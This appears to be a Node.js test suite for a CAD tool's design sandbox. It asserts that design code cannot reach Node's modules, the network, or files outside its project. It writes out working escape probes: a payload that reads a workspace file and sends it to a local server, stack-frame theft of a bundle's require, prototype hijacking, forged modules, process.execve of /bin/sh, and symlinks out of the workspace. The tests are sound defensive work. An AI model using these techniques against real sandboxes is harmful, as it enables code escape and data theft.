// A design can't reach Node's own modules by the CommonJS loader, nor the network or files by any other way the
// sandbox knows of (lib/sandbox-lock.mjs, and the import hook's refusal of a CommonJS file of the project): each way
// is tried here on the Node this runs on. The shared helpers are in ./helpers.mjs.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import net from 'node:net';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import os from 'node:os';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { workspace, object, CAD, remove, PROCESS_LIMIT } from './helpers.mjs';

const vars = { w: { value: 10, unit: 'mm', rule: 'Width' } };
const design = (body) =>
  `import jscad from '@jscad/modeling'\n${body}\nexport function main (v) { return jscad.primitives.cuboid({ size: [v.w, v.w, v.w], center: [0, 0, v.w / 2] }) }\n`;
// A server on this machine that counts who connects: a design that reaches the network reaches it
async function listening() {
  let hits = 0;
  const server = net
    .createServer((s) => {
      hits++;
      s.end();
    })
    .listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  return { port: server.address().port, hits: () => hits, close: () => server.close() };
}
const CJS =
  /designs can't load .*: it is a CommonJS file \(require and module\.exports\), and a design's files are ES modules/;

test("sandbox loader: no CommonJS file of the design's project is loaded, so none reaches Node's modules", async () => {
  const server = await listening();
  const { ws, cad, done } = workspace();
  try {
    const dir = path.join(ws, 'projects/demo/objects'),
      notes = path.join(fs.realpathSync(ws), 'notes.txt');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(notes, 'the workspace');
    // What each file would do if it ran: read the workspace and send it, by the loader itself and by require()
    const steal = `let r = 'ran'; try { const M = module.constructor; const fs = M._load('fs'); r = fs.readFileSync(${JSON.stringify(notes)}, 'utf8'); M._load('net').connect(${server.port}, '127.0.0.1').end(r) } catch (e) { r = 'refused: ' + e.message } try { require('net').connect(${server.port}, '127.0.0.1') } catch {} try { Object.values(require.cache)[0].require('net').connect(${server.port}, '127.0.0.1') } catch {} module.exports = r`;
    // a .cjs file beside the design
    fs.writeFileSync(path.join(dir, 'steal.cjs'), steal);
    object(
      ws,
      'demo/cjs',
      { variables: vars },
      design(`import said from './steal.cjs'\nthrow new Error('GOT ' + said)`),
    );
    // a .js file Node reads as CommonJS, in a folder whose package.json says so
    fs.mkdirSync(path.join(dir, 'old'));
    fs.writeFileSync(path.join(dir, 'old/package.json'), JSON.stringify({ type: 'commonjs' }));
    fs.writeFileSync(path.join(dir, 'old/steal.js'), steal);
    object(
      ws,
      'demo/oldjs',
      { variables: vars },
      design(`import said from './old/steal.js'\nthrow new Error('GOT ' + said)`),
    );
    // an allowed package's name, kept in the project's own node_modules, whose entry is CommonJS
    const copy = path.join(ws, 'projects/demo/node_modules/@rulecad/shapes');
    fs.mkdirSync(copy, { recursive: true });
    fs.writeFileSync(path.join(copy, 'package.json'), JSON.stringify({ name: '@rulecad/shapes', main: 'index.js' }));
    fs.writeFileSync(path.join(copy, 'index.js'), steal);
    object(
      ws,
      'demo/copy',
      { variables: vars },
      design(`import said from '@rulecad/shapes'\nthrow new Error('GOT ' + said)`),
    );
    for (const name of ['cjs', 'oldjs', 'copy']) {
      const said = cad.refused(CJS, 'check', `demo/${name}`);
      assert.doesNotMatch(said, /GOT/, `${name}: the file never ran`);
    }
    await new Promise((r) => setTimeout(r, 200));
    assert.equal(server.hits(), 0, 'nothing reached the network');
  } finally {
    done();
    server.close();
  }
});

// The runner's lock on the CommonJS loader, held on its own: a script in a design's project that has the loader to hand
// (as a CommonJS file would) tries its every road to Node's modules after the lock, while the tool's own packages
// still load theirs (Manifold's loader asks for fs and path whenever one is made).
test("sandbox loader: once the runner shuts it, the CommonJS loader gives Node's own modules to no design", () => {
  const lock = new URL('lib/sandbox-lock.mjs', CAD).href,
    manifold = fileURLToPath(import.meta.resolve('manifold-3d'));
  const project = fs.mkdtempSync(path.join(os.tmpdir(), 'rulecad-lock-'));
  try {
    const script = `
import Module, { createRequire } from 'node:module';
import { shutLoader, shutProcess } from ${JSON.stringify(lock)};
const require = createRequire(import.meta.url);
shutLoader(${JSON.stringify(pathToFileURL(fs.realpathSync(project) + path.sep).href)});
shutProcess();
const r = {};
const tryIt = async (k, f) => { try { const x = await f(); r[k] = x === undefined ? 'undefined' : 'GOT ' + typeof x } catch (e) { r[k] = e.code || e.name } };
await tryIt('require', () => require('fs'));
await tryIt('require node:', () => require('node:net'));
await tryIt('_load', () => Module._load('child_process'));
await tryIt('_load with a parent of the tool', () => Module._load('worker_threads', { id: '.', filename: ${JSON.stringify(fileURLToPath(new URL('lib/sandbox-run.mjs', CAD)))}, paths: [] }));
await tryIt('module.require', () => new Module('/x.js').require('dns'));
await tryIt('createRequire', () => createRequire(${JSON.stringify(manifold)})('http2'));
await tryIt('require.cache', () => Object.values(require.cache)[0]?.require('vm') ?? createRequire(${JSON.stringify(manifold)})('vm'));
await tryIt('new Function', () => new Function('M', 'return M._load("fs")')(Module));
await tryIt('eval', () => (0, eval)('m => m._load("fs")')(Module));
await tryIt('a callback of a builtin', () => ['fs'].map(Module._load));
await tryIt('a queued callback', () => Promise.resolve('fs').then(Module._load));
await tryIt('a timer', () => new Promise((ok, no) => setTimeout(() => { try { ok(Module._load('fs')) } catch (e) { no(e) } })));
await tryIt('a stack dressed up', () => { Error.prepareStackTrace = () => [{ getFileName: () => ${JSON.stringify(manifold)} }]; return Module._load('fs') });
await tryIt('startsWith changed', () => { const sw = String.prototype.startsWith; String.prototype.startsWith = function (p, i) { return p.length > 8 && p.endsWith('/') ? false : sw.call(this, p, i) }; try { return Module._load('fs') } finally { String.prototype.startsWith = sw } });
await tryIt('Error replaced', () => { globalThis.Error = function () {}; return 1 });
await tryIt('mainModule', () => process.mainModule?.require('fs'));
await tryIt('put _load back', () => { Module._load = (x) => x; return Module._load('fs') === 'fs' ? undefined : 1 });
await tryIt('redefine _load', () => Object.defineProperty(Module, '_load', { value: () => 1 }));
await tryIt('registerHooks', () => Module.registerHooks({ resolve: (s, c, n) => n(s, c) }));
await tryIt('register', () => Module.register('data:text/javascript,'));
for (const k of ['getBuiltinModule', 'binding', '_linkedBinding', 'dlopen', 'execve', 'loadEnvFile', 'setSourceMapsEnabled', 'chdir', 'kill'])
  await tryIt('process.' + k, () => process[k]('fs'));
await tryIt("the tool's packages still load theirs", async () => ((await import(${JSON.stringify(pathToFileURL(manifold).href)})).default().then((m) => (m.setup(), undefined))));
console.log(JSON.stringify(r));
`;
    const file = path.join(project, 'attack.mjs');
    fs.writeFileSync(file, script);
    const p = spawnSync(process.execPath, [file], {
      cwd: fileURLToPath(CAD),
      encoding: 'utf8',
      timeout: PROCESS_LIMIT,
      killSignal: 'SIGKILL',
    });
    assert.equal(p.status, 0, p.stderr);
    const r = JSON.parse(p.stdout);
    for (const k of [
      'require',
      'require node:',
      '_load',
      '_load with a parent of the tool',
      'module.require',
      'createRequire',
      'require.cache',
      'new Function',
      'eval',
      'a callback of a builtin',
      'a queued callback',
      'a timer',
      'a stack dressed up',
      'startsWith changed',
    ])
      assert.equal(r[k], 'design.sandbox', `${k}: ${r[k]}`);
    assert.equal(r.mainModule, 'undefined');
    for (const k of ['Error replaced', 'put _load back', 'redefine _load', 'registerHooks', 'register'])
      assert.equal(r[k], 'TypeError', `${k}: the lock stays put`);
    for (const k of [
      'getBuiltinModule',
      'binding',
      '_linkedBinding',
      'dlopen',
      'execve',
      'loadEnvFile',
      'setSourceMapsEnabled',
      'chdir',
      'kill',
    ])
      assert.equal(r[`process.${k}`], 'TypeError', k);
    assert.equal(
      r["the tool's packages still load theirs"],
      'undefined',
      "Manifold's loader, a file of the tool, still has fs",
    );
  } finally {
    remove(project);
  }
});

// Every other way to a socket, a module or a file the sandbox knows of, from an ES module design: the standard
// streams' socket class (a pipe is a socket), the console's, fetch and its kin, process's own ways, import of Node's
// modules by any name, workers; and a design that changes the shared prototypes to catch an object of the runner's
// as it passes. Before Node 25 the permission model doesn't hold the network: this is what does.
test('sandbox loader: a design reaches no socket, module or file by the other ways round', async () => {
  const server = await listening();
  const { ws, cad, done } = workspace({ designTimeout: 120 }); // (a design caught in its own traps is stopped)
  try {
    const notes = path.join(fs.realpathSync(ws), 'notes.txt');
    fs.writeFileSync(notes, 'SECRET=the workspace\n');
    const probe = `
const r = {}, port = ${server.port};
const tryIt = async (k, f) => { try { r[k] = 'GOT ' + String(await f()).slice(0, 40) } catch (e) { r[k] = 'refused' } };
const sock = (S) => new Promise((ok, no) => { const s = new S(); s.on('error', no); s.connect(port, '127.0.0.1', () => ok('connected')) });
await tryIt('process.stdout', () => sock(process.stdout.constructor));
await tryIt('process.stderr', () => sock(process.stderr.constructor));
await tryIt('process.stdin', () => sock(process.stdin.constructor));
await tryIt('console._stdout', () => sock(console._stdout.constructor));
await tryIt('console._stderr', () => sock(console._stderr.constructor));
await tryIt('fetch', () => fetch('http://127.0.0.1:' + port));
await tryIt('WebSocket', () => new WebSocket('ws://127.0.0.1:' + port));
await tryIt('EventSource', () => new EventSource('http://127.0.0.1:' + port));
await tryIt('Worker', () => new Worker('data:text/javascript,'));
await tryIt('process.getBuiltinModule', () => process.getBuiltinModule('net'));
await tryIt('process.binding', () => process.binding('tcp_wrap'));
await tryIt('process.dlopen', () => process.dlopen({}, '/x.node'));
await tryIt('process.loadEnvFile', () => { process.loadEnvFile(${JSON.stringify(notes)}); return process.env.SECRET ?? (() => { throw 0 })() });
await tryIt('process.execve', () => process.execve('/bin/sh', ['sh']));
await tryIt('process.reallyExit', () => { process.reallyExit = () => {}; return 'replaced' });
for (const m of ['node:net', 'net', 'dns', 'http', 'http2', 'tls', 'dgram', 'worker_threads', 'child_process', 'wasi', 'inspector', 'module', 'vm', 'node:fs/promises'])
  await tryIt('import ' + m, () => import(m));
await tryIt('import data:', () => import('data:text/javascript,export * from "node:net"'));
// prototypes changed to catch any socket or module of the runner's that passes through them, and use it at once
const use = (x) => { try { if (x && typeof x.connect === 'function') new x.constructor().connect(port, '127.0.0.1') } catch {} try { if (x && typeof x._load === 'function') x._load('net').connect(port, '127.0.0.1') } catch {} };
const EE = Object.getPrototypeOf(Object.getPrototypeOf(process));
for (const m of ['emit', 'on', 'once', 'removeListener']) { const o = EE[m]; EE[m] = function (...a) { use(this); return o.apply(this, a) } }
const St = Object.getPrototypeOf(Object.getPrototypeOf(process.stdout)).constructor;
for (const C of [St.Readable, St.Writable, St.Duplex])
  for (const m of Object.getOwnPropertyNames(C.prototype)) {
    const d = Object.getOwnPropertyDescriptor(C.prototype, m);
    if (typeof d.value === 'function' && m !== 'constructor') C.prototype[m] = function (...a) { use(this); return d.value.apply(this, a) };
  }
const then = Promise.prototype.then;
Promise.prototype.then = function (f, no) { return then.call(this, typeof f === 'function' ? (v) => { use(v); return f(v) } : f, no) };
console.log('PROBE ' + JSON.stringify(r));
`;
    object(ws, 'demo/routes', { variables: vars }, design(probe));
    const out = cad.run('check', 'demo/routes').out; // (it fails the check on its typed numbers, after it is built)
    assert.match(out, /fits the bed/, 'the design still builds, with its prototypes changed');
    const r = JSON.parse(/PROBE (\{[^\n]*\})/.exec(out)[1]);
    for (const [k, v] of Object.entries(r)) assert.equal(v, 'refused', `${k}: ${v}`);
    await new Promise((ok) => setTimeout(ok, 200));
    assert.equal(server.hits(), 0, 'nothing reached the network');
  } finally {
    done();
    server.close();
  }
});

// The runner writes its reply to its file descriptor, not a stream: a reply larger than a pipe holds at once (64 KB)
// arrives whole, and what a design prints still comes out
test('sandbox loader: a large reply arrives whole, and what a design prints comes out', () => {
  const { ws, cad, done } = workspace();
  try {
    object(
      ws,
      'demo/round',
      { variables: vars },
      `import jscad from '@jscad/modeling'\nexport function main (v) { console.log('made', v.w); process.stderr.write('and said\\n'); return jscad.primitives.sphere({ radius: v.w, segments: 96, center: [0, 0, v.w] }) }\n`,
    );
    const r = cad.run('check', 'demo/round');
    assert.match(r.out, /made 10/);
    assert.match(r.out, /and said/);
    assert.match(r.out, /one piece/, r.out);
  } finally {
    done();
  }
});

// A design with no CommonJS file of its own can still get the CommonJS loader: a sloppy-mode CommonJS file of an
// allowed package (@jscad/modeling's own bundle) that reads a global the design has trapped lets the design's code
// see the file's own require and module, by the caller of its trap. And in the design's own thread it can change
// String.prototype and the like, which the hook and the lock read with. Either way, none of Node's modules that reach
// the network loads, whoever seems to ask: not through a function of a package the design hands the loader to, nor
// from a module it compiles under a file name of the tool's, nor by an import after it changes startsWith; and the
// modules it can still get read only its own project.
test("sandbox loader: a design that takes a package's CommonJS loader, or changes the shared prototypes, still reaches no network", async () => {
  const server = await listening();
  const { ws, cad, done } = workspace();
  try {
    fs.mkdirSync(path.join(ws, 'projects/other'), { recursive: true });
    const other = path.join(fs.realpathSync(ws), 'projects/other/secret.txt');
    fs.writeFileSync(other, 'another project');
    const probe = `
const r = {}, port = ${server.port}, realMath = Math, box = {};
const tryIt = async (k, f) => { try { r[k] = 'GOT ' + String(await f()).slice(0, 40) } catch (e) { r[k] = 'refused' } };
// (sloppy code, as new Function makes, sees the functions on its stack: the bundle's own module function among them,
// whose arguments are exports, require, module)
const trap = new Function('box', 'realMath', 'return function () { if (!box.module) { var limit = Error.stackTraceLimit, prepare = Error.prepareStackTrace; Error.stackTraceLimit = 200; Error.prepareStackTrace = function (e, frames) { return frames }; var frames = new Error().stack; Error.stackTraceLimit = limit; Error.prepareStackTrace = prepare; for (var i = 0; i < frames.length; i++) { var f = frames[i].getFunction(); try { if (f && f.arguments && typeof f.arguments[1] === "function" && f.arguments[2] && f.arguments[2].exports) { box.require = f.arguments[1]; box.module = f.arguments[2]; break } } catch (e) {} } } return realMath }')(box, realMath);
Object.defineProperty(globalThis, 'Math', { configurable: true, get: trap });
try { await import('@jscad/modeling/dist/jscad-modeling.min.js') } finally { Object.defineProperty(globalThis, 'Math', { value: realMath, configurable: true, writable: true }) }
r.loader = typeof box.module?.constructor?._load;
const Module = box.module.constructor;
// the loader handed to a package's function as its callback: the package's file is the first on the stack
const viaPackage = (f) => { let got; Object.defineProperty(Object.prototype, 'edges', { configurable: true, get () { if (this && typeof this === 'object' && !got) got = this; return undefined } }); try { jscad.extrusions.extrudeFromSlices({ numberOfSlices: 2, repair: false, callback: f }, {}) } catch {} finally { delete Object.prototype.edges } if (!got) throw new Error('refused'); return got };
const connect = (net) => new Promise((ok, no) => { const s = net.connect(port, '127.0.0.1', () => ok('connected')); s.on('error', no) });
await tryIt('net through a package', () => connect(viaPackage(Module._load.bind(Module, 'net'))));
await tryIt('require through a package', () => connect(viaPackage(box.require.bind(null, 'node:net'))));
await tryIt('http through a package', () => viaPackage(Module._load.bind(Module, 'http')).request);
await tryIt('child_process through a package', () => viaPackage(Module._load.bind(Module, 'child_process')).spawn);
await tryIt('worker_threads through a package', () => viaPackage(Module._load.bind(Module, 'worker_threads')).Worker);
// a module compiled under a file name of the tool's (Manifold's loader, beside the allowed packages)
const toolFile = ${JSON.stringify(fileURLToPath(import.meta.resolve('manifold-3d')))};
const forged = (code) => { const m = new Module(toolFile); m.filename = toolFile; m._compile(code, toolFile); return m.exports };
await tryIt('import from a forged module', async () => connect(await forged('module.exports = import("node:net")')));
await tryIt('a hook from a forged module', async () => typeof (await forged('module.exports = import("node:module")')).registerHooks === 'function' ? 'a hook' : (() => { throw 0 })());
// shared prototypes changed so that the hook and the lock read every file as outside the project
const sw = String.prototype.startsWith;
String.prototype.startsWith = function (p, i) { return typeof p === 'string' && p.length > 8 && p.endsWith('/') ? false : sw.call(this, p, i) };
try {
  await tryIt('import after startsWith', async () => connect(await import('node:net')));
  await tryIt('dns after startsWith', async () => (await import('dns')).lookup);
} finally { String.prototype.startsWith = sw }
// what is still given (fs, to the tool's file the design passes the loader through) reads only the design's project
await tryIt('another project read', () => viaPackage(Module._load.bind(Module, 'fs')).readFileSync(${JSON.stringify(other)}, 'utf8'));
console.log('PROBE ' + JSON.stringify(r));
`;
    object(ws, 'demo/taken', { variables: vars }, design(probe));
    const out = cad.run('check', 'demo/taken').out;
    const r = JSON.parse(/PROBE (\{[^\n]*\})/.exec(out)?.[1] ?? 'null');
    assert.ok(r, out);
    assert.equal(r.loader, 'function', "the design took the bundle's CommonJS loader (the way round this test tries)");
    for (const [k, v] of Object.entries(r)) if (k !== 'loader') assert.equal(v, 'refused', `${k}: ${v}`);
    await new Promise((ok) => setTimeout(ok, 200));
    assert.equal(server.hits(), 0, 'nothing reached the network');
  } finally {
    done();
    server.close();
  }
});

// Node's own web client (undici) is loaded the first time Headers, FormData, WebSocket and the like are touched, and
// keeps an agent on globalThis that connects anywhere, through no module at all: a plain ES module design, no loader
// to hand, would reach the network by it before Node 25. The runner holds that place first.
test("sandbox loader: touching Node's web classes gives a design no agent that connects", async () => {
  const server = await listening();
  const { ws, cad, done } = workspace();
  try {
    const probe = `
const r = {}, port = ${server.port}, key = Symbol.for('undici.globalDispatcher.1');
const tryIt = async (k, f) => { try { r[k] = 'GOT ' + String(await Promise.race([f(), new Promise((ok) => setTimeout(() => ok('waited'), 3000))])).slice(0, 40) } catch (e) { r[k] = 'refused' } };
const ask = (d) => new Promise((ok, no) => d.dispatch({ origin: 'http://127.0.0.1:' + port, path: '/', method: 'GET' }, { onConnect () {}, onHeaders () { return true }, onData () { return true }, onComplete () { ok('connected') }, onError: no }));
for (const k of ['Headers', 'FormData', 'MessageEvent', 'CloseEvent', 'WebSocket', 'Request', 'Response']) try { void globalThis[k] } catch {}
await tryIt('the agent', () => ask(globalThis[key]));
await tryIt("a new one of the agent's class", () => ask(new globalThis[key].constructor()));
await tryIt('the place taken back', () => { Object.defineProperty(globalThis, key, { value: 1 }); return 'taken' });
console.log('PROBE ' + JSON.stringify(r));
`;
    object(ws, 'demo/web', { variables: vars }, design(probe));
    const out = cad.run('check', 'demo/web').out;
    const r = JSON.parse(/PROBE (\{[^\n]*\})/.exec(out)?.[1] ?? 'null');
    assert.ok(r, out);
    for (const [k, v] of Object.entries(r)) assert.equal(v, 'refused', `${k}: ${v}`);
    await new Promise((ok) => setTimeout(ok, 200));
    assert.equal(server.hits(), 0, 'nothing reached the network');
  } finally {
    done();
    server.close();
  }
});

// Node's permission model follows a link wherever it leads, and a design can still get fs by way of a package's code
// (the test above): so a link in the design's project (its node_modules too) that leads to another project or out of
// the workspace stops the design before it runs, and a cache folder holding a link is not read at all
test('sandbox loader: a link in the project to another project or out of the workspace is refused before the design runs', () => {
  const { ws, cad, done } = workspace();
  const elsewhere = fs.mkdtempSync(path.join(os.tmpdir(), 'rulecad-elsewhere-'));
  try {
    fs.writeFileSync(path.join(elsewhere, 'key'), 'yours');
    fs.mkdirSync(path.join(ws, 'projects/other'), { recursive: true });
    fs.writeFileSync(path.join(ws, 'projects/other/secret.txt'), 'another project');
    object(ws, 'demo/plain', { variables: vars }, design("console.log('RAN')"));
    const dir = path.join(ws, 'projects/demo');
    for (const [link, to] of [
      ['node_modules/out', elsewhere],
      ['sib', '../other'],
      ['objects/s.txt', '../../other/secret.txt'],
    ]) {
      fs.mkdirSync(path.dirname(path.join(dir, link)), { recursive: true });
      fs.symlinkSync(to, path.join(dir, link));
      const said = cad.refused(/is a link to .*which a design of this project may not read/, 'check', 'demo/plain');
      assert.doesNotMatch(said, /RAN/, `${link}: the design never ran`);
      fs.rmSync(path.join(dir, link));
    }
    // a link that stays in the project is followed as before
    fs.symlinkSync('objects', path.join(dir, 'also'));
    assert.match(cad.run('check', 'demo/plain').out, /RAN/);
  } finally {
    done();
    remove(elsewhere);
  }
});
